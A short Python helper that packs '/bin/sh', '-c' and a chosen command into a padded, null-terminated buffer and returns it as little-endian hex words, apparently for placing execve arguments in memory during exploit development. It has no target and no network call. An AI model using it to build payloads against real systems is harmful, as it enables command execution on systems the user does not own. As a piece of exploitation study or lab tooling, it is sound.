import struct


def prepare_command(cmd):
    """
    Wraps the command into 3 parts:
    1. "/bin/sh\x00" (8 bytes)
    2. "-c\x00\x00"     (4 bytes, padded for alignment)
    3. "cmd\x00"     (padded to 4 bytes)
    
    Returns list of little-endian hex strings for the contiguous buffer.
    """
    part1 = b"/bin/sh\x00" # rdi
    

    part2 = b"-c\x00\x00" # arg[1]
    
    part3 = cmd.encode('utf-8') + b"\x00" # arg[2]
    
    remainder = len(part3) % 4
    if remainder != 0:
        padding = 4 - remainder
        part3 += b"\x00" * padding
        
    full_payload = part1 + part2 + part3
        
    chunks = []
    
    for i in range(0, len(full_payload), 4):
        chunk = full_payload[i:i+4]
        val = struct.unpack('<I', chunk)[0]
        chunks.append(f"0x{val:08x}")
        
    return chunks


